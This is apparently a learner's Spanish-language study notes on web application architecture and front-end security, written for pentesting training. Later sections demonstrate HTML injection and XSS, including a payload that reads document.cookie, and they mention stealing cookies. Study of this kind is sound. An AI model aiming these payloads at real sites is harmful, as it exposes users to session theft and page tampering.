### Introduccion (1/17)

Las aplicaciones web son aplicaciones interactivas que corren sobre un navegador. Una de las arquitecturas más comunes empleadas en este tipo de aplicaciones suele ser la cliente-servidor para manejar las interacciones, aunque no es la más eficiente.

Usualmente podemos dividirlas en 2 componentes hablando en términos generales:

- El `front-end`, que se encarga de manejar todo lo que ve y/o con el que interactúa el usuario —llamémosle interfaz gráfica— y corre del lado del cliente (navegador: Google Chrome, Opera, Edge, etc.).
- El `back-end`, donde se maneja el "cerebro" de una aplicación web, dado que se encarga de procesar las solicitudes del usuario y devolver lo que este solicite.

#### Aplicaciones Web vs Sitios Web

Antiguamente en internet se solía interactuar principalmente con `sitios web` estáticos. ¿Qué quiere decir esto? Que son sitios que no pueden cambiar su contenido en tiempo real, o al menos no antes de la llegada de ciertas actualizaciones o uso de librerías de JavaScript — esto por lo menos para sitios web conocidos como `Web 1.0`; antes de esto era HTML puro, por lo que si querías que la información cambiara, los autores debían cambiarla manualmente.

Por otro lado, la mayoría de aplicaciones web o `Web 2.0` pueden cambiar su contenido de manera dinámica dependiendo de cómo interactúe el usuario. Además, otra gran diferencia es que las aplicaciones web son completamente funcionales y pueden desempeñar distintas funciones para el usuario final, mientras que los sitios web carecen de esto. Otras diferencias importantes son:

- **Modularidad**: las aplicaciones web se pueden dividir en varios módulos y/o componentes para cumplir X o Y función.
- **Responsividad**: que el diseño visual se adapte a cualquier pantalla o dispositivo desde el cual se acceda.
- **Funcionar en cualquier plataforma** sin ser optimizado para esta.

#### Aplicaciones Web vs Aplicaciones nativas del SO

A diferencia de las aplicaciones nativas del SO, las aplicaciones web son plataformas independientes que pueden correr en cualquier navegador, lo que les permite correr en cualquier sistema operativo. Estas aplicaciones no requieren obligatoriamente estar instaladas en tu dispositivo, ya que sus principales funcionalidades se ejecutan en un servidor remoto sin consumir demasiados recursos adicionales del usuario final.

#### Distribución de aplicaciones web

Existen un montón de aplicaciones web de código abierto que usan distintas organizaciones a lo largo del mundo, las cuales pueden ser modificadas al gusto y/o las necesidades de estas. Algunas de las aplicaciones web de código abierto más comunes son:

- [WordPress](https://wordpress.com/)
- [OpenCart](https://www.opencart.com/)
- [Joomla](https://www.joomla.org/)

También existen algunas que son de pago, las cuales son desarrolladas y mantenidas por organizaciones para venderlas a otras siguiendo generalmente un modelo de suscripción. Algunas de las más comunes son:

- [Wix](https://www.wix.com/)
- [Shopify](https://www.shopify.com/)
- [DotNetNuke](https://www.dnnsoftware.com/)

#### Riesgos de seguridad en aplicaciones web

A día de hoy podríamos decir que uno de los mayores blancos de ataque por los ciberdelincuentes son las aplicaciones web, esto porque son un objetivo común y generalmente lucrativo, lo cual representa un gran reto para las organizaciones independientemente de su tamaño.

Después de todo, las aplicaciones web pueden ser accesibles desde cualquier parte del mundo; cualquiera con internet y un navegador ya tiene superficie de ataque para estas apps. A día de hoy existe un vasto arsenal de herramientas automatizadas ya sea para atacar o escanear estas aplicaciones web que, en las manos equivocadas, puede generar gran daño y pérdidas a la organización. Pero como pentesters y profesionales de la ciberseguridad, tener acceso a estas herramientas nos permite evaluar y disminuir la superficie de ataque que puedan tener estos ciberdelincuentes, minimizando las pérdidas de las organizaciones y protegiendo sus recursos.

#### Atacando aplicaciones web

A día de hoy es muy común ver que muchas compañías, sin importar su tamaño, manejan 1 o más aplicaciones web. Pueden ir desde aplicaciones simples para p`**ublicar** anuncios o información manejadas por un `Content Management System` (CMS) como `WordPress`, hasta aplicaciones con funcionalidades complejas como inicios de sesión que soportan autenticación con distintos roles: desde usuarios básicos (privilegios mínimos) hasta usuarios con roles de administrador (privilegios máximos o superusuarios). Si bien a día de hoy no es tan común encontrar servicios o hosts expuestos directamente que puedan ser explotados por medio de `well known exploits` (técnicas o herramientas para explotar vulnerabilidades bien documentadas que generalmente ya se encuentran parchadas), a veces sucede.

Las aplicaciones web representan una vasta superficie de ataque, y más por su naturaleza evolutiva y constante cambio, que si bien en ocasiones puede representar nuevas formas de protegerse o innovadoras funcionalidades, a veces introducen nuevos vectores de ataque que están ahí esperando que alguien los encuentre — preferiblemente un profesional de la ciberseguridad antes que un actor malicioso.

Algunos de los ejemplos de ataques más comunes en el mundo real son:

| Ataque | Escenario del mundo real |
|---|---|
| Inyección SQL | Obtener los usuarios de un `Directorio Activo` y luego realizar un password spraying contra un portal de correo electrónico o una VPN. |
| File Inclusion (Inclusión de archivos) | Leer el código fuente para encontrar una página o directorio oculto que expone funcionalidad adicional que puede usarse para ganar ejecución remota de código (RCE). |
| Unrestricted File Upload (Carga de archivos sin restricción) | Una app que permite subir una foto de perfil acepta cualquier tipo de archivo (no solo imágenes) → se sube código malicioso → control total del servidor de la aplicación web. |
| IDOR (Insecure Direct Object Referencing) | Combinado con broken access control: editás tu perfil yendo a `/user/701/edit-profile`; si cambiás el 701 por 702, podés editar el perfil de otro usuario. |
| Broken Access Control (Control de acceso roto) | Al registrar un usuario, el POST manda `username=bjones&password=Welcome1&email=...&roleid=3`. Si manipulás el parámetro `roleid` y lo cambiás a 0 o 1, podés registrar un usuario administrador y acceder a funciones no previstas de la app. |

### Diseño de aplicación Web (2/17)

No hay 2 aplicaciones web que sean totalmente idénticas, dado que los negocios crean aplicaciones web para distintos públicos y/o propósitos, lo que lleva a que estén diseñadas y programadas de formas distintas. Es muy importante entender cómo operan las aplicaciones web tras bambalinas, su estructura, cómo interactúan sus componentes y cómo se ajustan a la infraestructura de las organizaciones.

Los diseños de aplicaciones web consisten en distintas capas, las cuales podemos resumir en 3 grandes categorías:

| Categoría | Descripción |
|----|----|
| `Infraestructura de aplicaciones web` | Describe todo aquello que podemos llamar estructura de componentes necesarios, como por ejemplo la base de datos, usada para que la aplicación web funcione como debería. |
| `Componentes de aplicaciones web` | Representa todos los componentes con los que la aplicación web interactúa, los cuales podemos dividir en 3 áreas de forma general: `UX/UI`, `Client` y `Server`. |
| `Arquitectura de las aplicaciones web` | La arquitectura representa la relación que existe entre los componentes de las aplicaciones web, los cuales siguen ciertos patrones o formas de comportamiento para cumplir con el propósito requerido para la aplicación web. |

#### Infraestructura de aplicaciones web

Las aplicaciones web tienen muchas configuraciones de infraestructura, las cuales también podemos llamar modelos. Algunas de las más comunes las podemos agrupar en estos 4 tipos:

- `Cliente-Servidor`
- `Un servidor`
- `Muchos servidores - Una base de datos`
- `Muchos servidores - Muchas bases de datos`

##### Cliente-Servidor

Es uno de los modelos más comunes que existe. En este modelo o arquitectura las aplicaciones se dividen en 2 componentes: uno es el `front-end`, manejado por la parte del cliente (el navegador: Chrome, Edge, Opera, etc.), el cual maneja toda la parte visual o con lo que interactúa el usuario; y el `back-end`, manejado por la parte del servidor, el cual se encarga de procesar toda la lógica de la aplicación web.

Cuando un usuario hace click en un componente de la web o ingresa a una URL para acceder al sitio, el `cliente` (navegador) manda una solicitud `HTTP` al `servidor`, el cual interpreta esta solicitud y realiza las funciones necesarias para cumplirla; una vez completado, el `servidor` devuelve el recurso que el usuario solicitó, en caso de que la solicitud se complete con éxito.

Si bien es uno de los modelos más usados en aplicaciones web en el mundo, no suele ser el más eficiente. Esto es porque al ser una arquitectura que tiene básicamente un solo "puente" para comunicarse (o 2 nodos de comunicación, por dar un ejemplo), esto causa que haya un solo punto de falla o cuello de botella. Lo podríamos ejemplificar así: imagina que 2 ciudades están conectadas por un solo puente o camino —la ciudad A y la ciudad B— y hay comercio entre ambas, el cual pasa por ese puente. Cuando hay poca gente, pocos ciudadanos y comerciantes, no hay problema porque en el puente hay suficiente espacio para que todos transiten. Pero ahora imagina que las ciudades crecen y ahora hay mucha más gente y comerciantes, y todos intentan viajar entre las 2 ciudades: al ser tantos y ser un solo punto de tránsito, el puente simplemente colapsa —el camino se llena y hay un atasco masivo. Lo mismo ocurre con este modelo: es bueno cuando no se tiene muchos usuarios; es eficiente y barato, pero si empieza a tener demasiados usuarios, la arquitectura simplemente no puede soportarlo, generando indirectamente un DoS o ataque de denegación de servicio.

##### Un Servidor

En esta arquitectura básicamente tenemos todo en un mismo lugar. ¿Qué quiere decir esto? Como lo dice su nombre, manejamos `un servidor` donde se encuentran la base de datos, el servidor web y la aplicación (o aplicaciones) web. Y si bien es barato y fácil de implementar, es un gran riesgo de seguridad, porque tener todos tus recursos valiosos en un mismo punto hace que si te vulneran un solo punto, por consiguiente todo lo demás también queda vulnerable o a disposición de ese mismo ataque.

##### Muchos servidores - Una base de datos

Este modelo separa la base de datos en un servidor dedicado solo a la base de datos, y separa las aplicaciones web en distintos nodos de servidores que se conectan a una misma base de datos para almacenar y recuperar datos. Podemos verlo bien sea como "una base de datos" que conecta a "un solo servidor", o "varios servidores" que conectan a "una base de datos".

Este modelo permite a varios nodos de servidores conectarse a una única base de datos sin necesidad de sincronizar la información entre ellos.

La principal ventaja que nos trae este modelo, tanto desde el punto de vista de un desarrollador como de seguridad, es la **segmentación**. Esto porque, para el desarrollador, segmentar un sistema o sistemas le permite balancear la carga que estos reciben, lo que les permite operar casi sin fallas; y desde el punto de vista de seguridad es como separar tus valiosos recursos en más de una bóveda. ¿Qué quiere decir esto? Si vulneran o comprometen una, las demás están aisladas — aunque a veces puedan saltar de una a otra y vulnerar más de una. Esta segmentación nos permite proteger más fácilmente un sistema.

##### Muchos servidores - Muchas bases de datos

Este modelo es similar al anterior, pero con la diferencia de que los nodos de servidores en este caso tienen conexión a más de una base de datos, lo que permite separar información compartida entre los servidores e información privada dedicada a cada nodo específico. Además, este modelo cumple un propósito de **redundancia**, esto porque si una sola base de datos se cae, las demás continúan operando con normalidad, además de mantener la integridad de la información, ya que al tener múltiples DBs se tienen múltiples backups.

Si bien es un modelo complejo de implementar y requiere distintas herramientas para su mantenimiento o funcionamiento correcto —como lo pueden ser balanceadores de carga—, esta arquitectura es de las mejores que se pueden implementar en términos de desarrollo y ciberseguridad, de forma similar a otros modelos como el de `microservicios`.

#### Componentes de aplicaciones web

Cada aplicación web puede tener distintos componentes, y esto puede variar según el modelo o arquitectura, pero de manera general podemos separarlos así:

1. `Cliente`: el navegador o la parte desde la cual el usuario final interactúa con la aplicación web.
2. `Servidor`: el servidor web donde se aloja la aplicación, la lógica de la aplicación web (el código o el programa) y la base de datos.
3. `Servicios` (microservicios): integraciones de terceros o integraciones de aplicación web.
4. `Funciones` (Serverless): funciones de código, normalmente usadas en aplicaciones serverless.

#### Arquitectura de aplicaciones web

Los componentes de aplicaciones web se pueden dividir en 3 capas, llámese arquitectura de 3 capas:

| Capa | Descripción |
|----|----|
| `Capa de presentación` | Esta capa se centra principalmente en los componentes UI de la aplicación web y permite la comunicación entre la aplicación y el sistema. Recibe sus recursos desde el `cliente` o navegador, generalmente en forma de HTML, CSS y JS, o en frameworks de `front-end` como pueden ser React o Vue (los cuales son derivados de JS). |
| `Capa de aplicación` | Esta capa se encarga de procesar las solicitudes realizadas por el cliente en forma de peticiones web o peticiones HTTP, proceso donde valida información como autorización, privilegios y qué datos debe devolver al cliente — esto asegura que se devuelva la información o los datos que se solicitaron, ni más ni menos. |
| `Capa de datos` | La capa de datos trabaja en conjunto con la capa de aplicación para determinar o acceder a la información que está solicitando el cliente, y es donde se almacena la información o los datos. |

Este es un ejemplo de arquitectura, pero existen muchas más, las cuales pueden variar según propósito, costos, tiempo, necesidades y gustos del cliente u organización que necesita la aplicación web.

##### Microservicios

La arquitectura de microservicios la podemos definir como un grupo de servicios que operan por separado pero en conjunto para que un sistema cumpla con el propósito y/o función para el que fue creado. Por ejemplo, podemos poner una tienda en línea (sea de lo que sea) y separarla en los siguientes módulos o microservicios:

- Registro
- Búsqueda
- Pagos
- Calificaciones
- Reseñas

Estos componentes se comunican con el cliente y entre ellos. La comunicación entre microservicios es **stateless**, lo que quiere decir que la request y la response son independientes — esto porque los datos se almacenan por separado de cada microservicio. El uso de microservicios se considera **arquitectura orientada a servicios (SOA)**: una colección de funciones automatizadas enfocadas en un solo objetivo de negocio, aunque estos microservicios dependen unos de otros.

Otro punto esencial: los microservicios pueden estar escritos en **distintos lenguajes de programación** y aun así interactuar entre sí. Beneficios que menciona el módulo: agilidad, escalado flexible, despliegue fácil, código reutilizable y resiliencia.

##### Serverless

Los cloud providers (AWS, GCP, Azure, entre otros) ofrecen arquitecturas serverless: plataformas con frameworks para construir aplicaciones web sin preocuparse por los servidores. Estas aplicaciones corren en **contenedores de computación stateless** (Docker, por ejemplo).

La gracia para la empresa: flexibilidad para construir y desplegar sin manejar infraestructura — todo el manejo de servidores lo hace el cloud provider, eliminando la necesidad de provisionar, escalar y mantener los servers que corren las apps y las bases de datos.

#### Seguridad en la arquitectura

Entender la arquitectura general de las aplicaciones web (y el diseño específico de cada una) es clave al pentestearlas. En muchos casos una vulnerabilidad no viene de un error de programación, sino de un **error de diseño en la arquitectura**.

Ejemplos del módulo:

- Una app puede tener toda su funcionalidad core implementada de forma segura, pero por falta de medidas de control de acceso en su diseño (ej. mal uso de **RBAC** — Role-Based Access Control), los usuarios pueden acceder a funciones de admin no previstas o a información privada de otros usuarios sin tener los privilegios para ello. Arreglar esto exige un cambio de diseño significativo: costoso y lento.
- Si después de explotar una vulnerabilidad y ganar control del back-end server **no encontramos la base de datos**, puede significar que está hosteada en un servidor separado (modelo muchas servers - una DB, o muchas DBs). Puede que solo encontremos parte de los datos — señal de que hay varias bases de datos en uso.

Por eso la seguridad debe considerarse en **cada fase** del desarrollo de la aplicación web, y los pentests deben llevarse a cabo a lo largo de todo el ciclo de vida del desarrollo.

### Front End vs Back End (3/17)

Seguramente hemos escuchado los términos desarrollo front end y back end, o el de Full Stack, que refiere a ambos. Se están volviendo sinónimo de "desarrollo web", pero son cosas muy distintas: cada uno habla de un lado distinto de la aplicación, y cada uno funciona y se comunica en áreas diferentes.

#### Front End

El front end de una aplicación web contiene los componentes del usuario, ejecutados directamente en su navegador (client-side). Estos componentes forman el código fuente de la página que vemos al visitar una aplicación web y usualmente incluyen HTML, CSS y JavaScript, los cuales son interpretados en tiempo real por el navegador.

Esto incluye todo lo que el usuario ve y con lo que interactúa: los elementos principales de la página como el título y el texto (`HTML`), el diseño y la animación de todos los elementos (`CSS`), y qué función cumple cada parte de la página (`JavaScript`).

En las aplicaciones web modernas, los componentes front end deben adaptarse a cualquier tamaño de pantalla y funcionar en cualquier navegador de cualquier dispositivo — esto contrasta con los componentes back end, que usualmente se escriben para una plataforma u OS específico. Si el front end no está bien optimizado, puede hacer que toda la aplicación se sienta lenta o no responda, y en ese caso algunos usuarios van a pensar que el servidor de hosting o su internet es lenta, cuando el problema está enteramente del lado del cliente, en el navegador del usuario. Por eso el front end debe estar optimizado para la mayoría de plataformas, dispositivos (¡incluido el móvil!) y tamaños de pantalla.

Aparte del desarrollo del código front end, otras tareas relacionadas son:

- Diseño visual / concepto web (Web Design)
- Diseño de la interfaz de usuario (UI)
- Diseño de la experiencia de usuario (UX)

#### Back End

El back end de una aplicación web maneja toda la funcionalidad core de la aplicación, todo lo cual se ejecuta en el servidor back end, el cual procesa todo lo requerido para que la aplicación web corra correctamente. Es la parte que quizás nunca vemos ni con la que interactuamos directamente, pero sin un back end un sitio web no es más que una colección de páginas estáticas.

Los 4 componentes principales del back end son:

| Componente | Descripción |
|---|---|
| `Back end Servers` | El hardware y el sistema operativo que hospeda todos los demás componentes; usualmente corren en Linux, Windows o en contenedores. |
| `Web Servers` | Manejan las requests y conexiones HTTP. Ejemplos: Apache, NGINX e IIS. |
| `Databases` | Almacenan y recuperan los datos de la aplicación web. Relacionales: MySQL, MSSQL, Oracle, PostgreSQL. No relacionales: NoSQL, MongoDB. |
| `Development Frameworks` | Se usan para desarrollar el core de la aplicación web. Ejemplos conocidos: Laravel (PHP), ASP.NET (C#), Spring (Java), Django (Python) y Express (NodeJS JavaScript). |

También es posible hospedar cada componente del back end en su propio servidor aislado, o en contenedores aislados usando servicios como Docker. Para mantener una separación lógica y mitigar el impacto de las vulnerabilidades, distintos componentes de la aplicación web — como la base de datos — pueden instalarse en un contenedor Docker, mientras la aplicación principal está en otro, aislando cada parte de las vulnerabilidades que puedan afectar a los otros contenedores. También es posible separar cada uno en su servidor dedicado, lo cual puede ser más costoso en recursos y tiempo de mantenimiento — depende del caso de negocio y del diseño/funcionalidad de la aplicación.

Algunos de los trabajos principales que realizan los componentes back end:

- Desarrollar la lógica y los servicios principales del back end de la aplicación web.
- Desarrollar el código principal y las funcionalidades de la aplicación web.
- Desarrollar y mantener la base de datos del back end.
- Desarrollar e implementar librerías para ser usadas por la aplicación web.
- Implementar necesidades técnicas/de negocio de la aplicación web.
- Implementar las APIs principales para la comunicación de los componentes front end.
- Integrar servidores remotos y servicios cloud a la aplicación web.

#### Asegurando Front/Back End

Aunque en la mayoría de los casos no tengamos acceso al código back end para analizar las funciones individuales y la estructura del código, eso no hace que la aplicación sea invulnerable — igual puede ser explotada mediante varios ataques de inyección, por ejemplo.

Supongamos que una función de búsqueda en una aplicación web no procesa correctamente las consultas de búsqueda: en ese caso podemos usar técnicas específicas para manipular las queries de tal forma que ganemos acceso no autorizado a datos específicos de la base de datos (**SQL injections**), o incluso ejecutar comandos del sistema operativo a través de la aplicación web, también conocido como **Command Injections**.

- **Whitebox Pentesting**: cuando tenemos acceso completo al código fuente de los componentes front end, podemos hacer code review para encontrar vulnerabilidades.
- **Blackbox Pentesting**: el código fuente de los componentes back end se guarda en el servidor back end, así que por defecto no tenemos acceso a él, lo que nos fuerza a hacer pentesting a ciegas. Pero algunas aplicaciones web son open source (acceso al código), y algunas vulnerabilidades como **Local File Inclusion** pueden permitirnos obtener el código fuente del servidor back end. Con ese código en mano podemos hacer code review del back end para entender cómo funciona la aplicación, encontrar datos sensibles en el código (como contraseñas) e incluso encontrar vulnerabilidades que serían difíciles o imposibles de hallar sin acceso al fuente.

El top 20 de errores más comunes que cometen los desarrolladores web, esenciales para nosotros como pentesters:

| No. | Error |
|---|---|
| 1 | Permitir que datos inválidos entren a la base de datos |
| 2 | Enfocarse en el sistema como un todo |
| 3 | Establecer métodos de seguridad desarrollados por uno mismo |
| 4 | Tratar la seguridad como el último paso |
| 5 | Almacenar contraseñas en texto plano |
| 6 | Crear contraseñas débiles |
| 7 | Almacenar datos sin cifrar en la base de datos |
| 8 | Depender excesivamente del lado del cliente |
| 9 | Ser demasiado optimista |
| 10 | Permitir variables vía el pathname de la URL |
| 11 | Confiar en código de terceros |
| 12 | Hard-codear cuentas backdoor |
| 13 | SQL injections sin verificar |
| 14 | Remote file inclusions |
| 15 | Manejo inseguro de datos |
| 16 | Fallar en cifrar datos correctamente |
| 17 | No usar un sistema criptográfico seguro |
| 18 | Ignorar la capa 8 (el factor humano) |
| 19 | No revisar las acciones de los usuarios |
| 20 | Misconfiguraciones del Web Application Firewall |

Estos errores llevan a las vulnerabilidades del **OWASP Top 10**, que veremos en otros módulos:

| No. | Vulnerabilidad |
|---|---|
| 1 | Broken Access Control |
| 2 | Cryptographic Failures |
| 3 | Injection |
| 4 | Insecure Design |
| 5 | Security Misconfiguration |
| 6 | Vulnerable and Outdated Components |
| 7 | Identification and Authentication Failures |
| 8 | Software and Data Integrity Failures |
| 9 | Security Logging and Monitoring Failures |
| 10 | Server-Side Request Forgery (SSRF) |

Es importante ir familiarizándose con estas fallas y vulnerabilidades, ya que forman la base de muchos de los temas que cubriremos en futuros módulos web e incluso no web. Como pentesters, debemos ser capaces de identificar, explotar y explicar competentemente estas vulnerabilidades para nuestros clientes.

### HTML (4/17)

*Sección de repaso — conceptos base ya cubiertos por mi formación en desarrollo web. Solo lo esencial + el dato de seguridad.*

HTML (HyperText Markup Language) es el componente más dominante del front end: contiene los elementos básicos de cada página (títulos, forms, imágenes) que el browser interpreta y muestra. Los elementos se anidan en forma de árbol (igual que XML): el `<html>` contiene `<head>` (título, CSS/JS no visibles) y `<body>` (todo lo visible). Cada elemento se abre y cierra con tags (`<p>...</p>`), y puede llevar `id` o `class` para que CSS lo formatee.

#### URL Encoding (percent-encoding) — dato clave

Los browsers solo pueden usar ASCII en URLs (alfanuméricos + algunos especiales). Todo carácter fuera de ese set se reemplaza por `%` + dos dígitos hex:

| Carácter | Encoding |
|---|---|
| espacio | `%20` (o `+`) |
| `'` | `%27` |
| `"` | `%22` |
| `#` | `%23` |
| `%` | `%25` |
| `&` | `%26` |

- Herramientas: Burp Suite (decoder/encoder integrado), herramientas online.
- **Por qué importa para pentesting**: cuando inyectás payloads (SQLi, XSS) por URLs, muchos caracteres peligrosos van encodeados — saber leer y escribir `%27` (= comilla simple) es lectura básica de payloads. Se conecta directo con el SQLi que hiciste en appointment.

#### DOM

Cada elemento es un nodo del **DOM** (Document Object Model — estándar W3C): interfaz neutral de plataforma/lenguaje que permite acceder y actualizar dinámicamente el contenido, estructura y estilo de un documento. 3 partes: Core DOM (todos los tipos de documento), XML DOM, HTML DOM. Se referencia como `document.head`, `document.h1`, etc.

Se puede localizar cualquier elemento por `id`, tag name o class name → ver el source de un elemento específico y buscar issues. Esto es la base para manipular el DOM con vulnerabilidades front end como **XSS** (crear o modificar elementos para nuestros fines).

### Cascading Style Sheets (CSS) (5/17)

*Sección de repaso — base de desarrollo web ya cubierta. Esencial + el dato de enumeración.*

CSS (Cascading Style Sheets) es el lenguaje de estilos que acompaña a HTML para formatear los elementos: fuente, tamaño, colores, alineación, posición, bordes, márgenes, etc. Cada versión de CSS agrega capacidades y los browsers se actualizan para soportarlas.

#### Sintaxis

El estilo se define por elemento o clase entre llaves: `elemento { propiedad: valor; }`. Por eso los elementos HTML llevan `id` o `class` — para referenciarlos desde CSS (o JS). Ejemplo:

```css
body { background-color: black; }
h1  { color: white; text-align: center; }
p   { font-family: helvetica; font-size: 10px; }
```

También hace animaciones avanzadas (`@keyframes`, `animation`, `animation-duration`, `animation-direction`...) y se combina con JavaScript para cálculos dinámicos, ajustar estilos sobre la marcha o animaciones reactivas al mouse/teclado. Sirve incluso fuera de HTML: XML, SVG y UIs de apps móviles.

#### Frameworks CSS

Colecciones de hojas de estilo y diseños listos para usar — aceleran el desarrollo y vienen optimizados para uso con JS en web apps. Los más comunes:

- Bootstrap
- SASS
- Foundation
- Bulma
- Pure

**Dato de pentesting**: reconocer el framework CSS (y su versión) de una app = fingerprinting tecnológico. Es exactamente lo que hace Wappalyzer (esa extensión que tenés instalada — la pestaña "Upgraded - Wappalyzer" de tu Pwnbox). Saber qué framework corre el objetivo apunta a vulnerabilidades conocidas de esa versión y a cómo está estructurado el front end.

### JavaScript (6/17)

*Sección de repaso — lenguaje dominado a nivel universitario. Solo lo que conecta con seguridad.*

JavaScript es uno de los lenguajes más usados del mundo: principalmente para desarrollo web y móvil. Corre en el front end, dentro del browser (toda la funcionalidad e interactividad de una página), pero también tiene implementaciones de back end como **NodeJS**, con las que se desarrollan aplicaciones web completas. Sin JS, una página sería mayormente estática.

#### Carga en la página

Dentro del source, el JS se carga con el tag `<script>`:

```html
<script type="text/javascript">..código JS..</script>   <!-- inline -->
<script src="./script.js"></script>                     <!-- remoto -->
```

Ejemplo básico: `document.getElementById("button1").innerHTML = "Changed Text!";` — cambia el contenido del elemento `button1`. Para experimentar: JSFiddle (testear JS/CSS/HTML y guardar snippets).

#### Uso

Las web apps modernas dependen fuertemente de JS: actualizar la vista en tiempo real, actualizar contenido dinámicamente, aceptar y procesar input del usuario, y **automatizar procesos complejos y hacer HTTP requests al back end para enviar/recibir datos, vía tecnologías como Ajax**. Todos los browsers modernos traen engines JS que ejecutan código client-side sin depender del webserver para actualizar la página → muy rápido.

#### Frameworks JS

Conforme las apps se vuelven más avanzadas, usar JS puro para todo es ineficiente. Los frameworks traen librerías que simplifican funcionalidades avanzadas (login, registro) e introducen tecnologías como HTML dinámico en vez de estático. Compilan a JS (o lo usan directamente). Los más comunes:

- Angular
- React
- Vue
- jQuery

#### Lo que importa desde el lado ofensivo

- **Todo el JS del cliente es visible**: cualquier validación hecha solo en JS (contraseñas chequeadas client-side, lógica de roles, secrets en el código) es pública → *never trust the client* (error #8 del top 20: depender excesivamente del lado del cliente).
- **Manipulación del DOM** = el mecanismo que explota XSS: crear/modificar elementos, robar cookies si no son `HttpOnly`, redirigir formularios.
- Los frameworks transpilan y minifican el código — leer el bundle requiere DevTools formateado, pero la lógica sigue ahí.
- El archivo `<script src>` remoto es un recurso más para leer: ahí suele vivir lógica sensible que los devs olvidan que es pública.
- Fingerprinting: saber si el objetivo usa React/Vue/Angular/jQuery (y qué versión) delata la stack del front end — otra señal para Wappalyzer.

### Sensitive Data Exposure (7/17)

Todos los componentes front end con los que interactuamos corren del lado del cliente. Por eso, si son atacados, no representan una amenaza directa al core back end de la aplicación y usualmente no llevan a daño permanente. Pero como se ejecutan client-side, **ponen al usuario final en peligro** de ser atacado y explotado si tienen vulnerabilidades. Y ojo: si una vulnerabilidad front end se usa contra usuarios admin, puede resultar en acceso no autorizado, acceso a datos sensibles, interrupción del servicio y más.

Aunque la mayoría del pentesting web se concentra en el back end, es importante testear también el front end: a veces estas vulnerabilidades sirven para ganar acceso a funcionalidad sensible (ej. un admin panel), lo que puede llevar a comprometer el servidor entero.

#### ¿Qué es Sensitive Data Exposure?

Es la **disponibilidad de datos sensibles en texto claro para el usuario final**. Generalmente se encuentra en el source code de la página (el page source del front end — ojo: el HTML de la aplicación, NO el código back end que solo vive en el servidor).

Cómo verlo:
- Click derecho → **View Page Source** (o `ctrl + u`)
- Si el developer deshabilitó el click derecho, no importa: `ctrl + u` igual funciona, o se ve vía proxy como **Burp Suite**

#### ¿Qué se puede encontrar en el page source?

- **Credenciales de login** (en comentarios de desarrolladores)
- Hashes
- Comentarios con **TODO** olvidados (ej. `&lt;!-- TODO: remove test credentials test:test --&gt;` — esas creds de test pueden seguir siendo válidas)
- Links o directorios expuestos
- Información de usuarios expuesta
- Páginas de test, parámetros de debug, funcionalidad oculta

Todo esto puede aprovecharse para avanzar dentro de la aplicación o incluso en su infraestructura de soporte (webserver, database server). Por eso, **una de las primeras cosas al evaluar una app web es revisar el page source** buscando "low-hanging fruit": credenciales expuestas o links ocultos.

Existen herramientas automatizadas que escanean y analizan el page source para identificar paths, directorios y otra info sensible.

#### Prevención

- El source front end debería contener **solo el código necesario** para que la app funcione — sin código extra ni comentarios innecesarios.
- Clasificar los tipos de datos y aplicar controles sobre qué se puede exponer client-side.
- Los devs deberían revisar el código cliente para no dejar comentarios ni links ocultos.
- Técnicas como **JS packing/obfuscation** reducen las chances de exponer datos sensibles vía JavaScript y pueden evitar que herramientas automatizadas los encuentren.


### HTML Injection (8/17)

Otro aspecto importante de la seguridad del front end es **validar y sanitizar el input del usuario**. En muchos casos esa validación se hace en el back end, pero hay input que nunca llega al back end: se procesa y renderiza **completamente en el front end** (JavaScript del lado del cliente). Por eso es crítico validar y sanitizar en **ambos** lados.

La **HTML injection** ocurre cuando input del usuario sin filtrar se muestra en la página. Puede pasar de dos formas:
- El server **recupera código previamente enviado** (ej. un comentario de usuario guardado en la base de datos) y lo renderiza tal cual.
- El front end **muestra directamente input sin filtrar** vía JavaScript.

Cuando el usuario tiene control total de cómo se muestra su input, puede enviar código HTML y el browser lo renderiza como parte de la página. Eso incluye HTML malicioso, como:
- **Un formulario de login externo**: se inyecta un form falso que engaña a usuarios para que "logueen", enviando sus credenciales a un server malicioso que las recolecta para otros ataques (phishing dentro de la página legítima).
- **Web page defacing**: inyectar HTML nuevo para cambiar la apariencia de la página, insertar ads maliciosos o cambiarla por completo. Esto puede causar **daño reputacional severo** a la empresa que hostea la app.

#### Ejemplo del módulo

Página básica con un botón "Click to enter your name": al click, un `prompt()` pide el nombre y lo muestra como "Your name is ...". Mirando el page source, no hay **ninguna sanitización**: el input se concatena directo al DOM:

```html
<script>
    function inputFunction() {
        var input = prompt("Please enter your name", "");
        if (input != null) {
            document.getElementById("output").innerHTML = "Your name is " + input;
        }
    }
</script>
```

Test de HTML injection: meter un snippet HTML como nombre. El módulo prueba con un `<style>` que cambia el background de la página:

```html
<style> body { background-image: url('https://academy.hackthebox.com/images/logo.svg'); } </style>
```

Resultado: el background cambia al instante — el HTML se renderizó. Como todo ocurre del lado del cliente, **refrescar la página resetea todo** (no hay persistencia; para persistencia el código tendría que guardarse en el back end, ej. un comentario).

#### La idea clave

HTML injection suele ser el **paso previo conceptual del XSS**: si en vez de HTML inyectás `<script>alert(1)</script>` y el browser lo ejecuta, ya no es solo "mostrar HTML" — es ejecutar código JavaScript (eso es XSS). La sanitización evita ambos: todo input del usuario debe tratarse como texto, no como markup.

### Cross-Site Scripting (XSS) (9/17)

Las vulnerabilidades de HTML injection se pueden aprovechar para realizar ataques **Cross-Site Scripting (XSS)**: inyectar código JavaScript para que se ejecute del lado del cliente. Una vez que podemos ejecutar código en la máquina de la víctima, podemos potencialmente acceder a su cuenta o incluso a su máquina.

El XSS es muy similar en la práctica al HTML injection, pero en vez de inyectar solo código HTML, inyectamos **JavaScript para ataques más avanzados** del lado del cliente.

#### Los 3 tipos principales de XSS

| Tipo | Descripción |
|---|---|
| **Reflected XSS** | Ocurre cuando el input del usuario se muestra en la página **después de procesarlo** (ej. un resultado de búsqueda o un mensaje de error). El payload viaja en la request y se refleja en la response. |
| **Stored XSS** | Ocurre cuando el input del usuario **se guarda en la base de datos del back end** y luego se muestra al recuperarlo (ej. posts o comentarios). Mucho más peligroso: el payload persiste y ataca a todo usuario que vea ese contenido. |
| **DOM XSS** | Ocurre cuando el input del usuario se muestra **directamente en el browser** y se escribe a un objeto del HTML DOM (ej. un username vulnerable o el título de la página). Todo ocurre client-side; el server ni siquiera ve el payload. |

#### Ejemplo práctico (misma página vulnerable de la 8/17)

Como no había ninguna sanitización, la misma página era vulnerable a XSS. El payload de prueba del módulo:

```javascript
#"><img src=/ onerror=alert(document.cookie)>
```

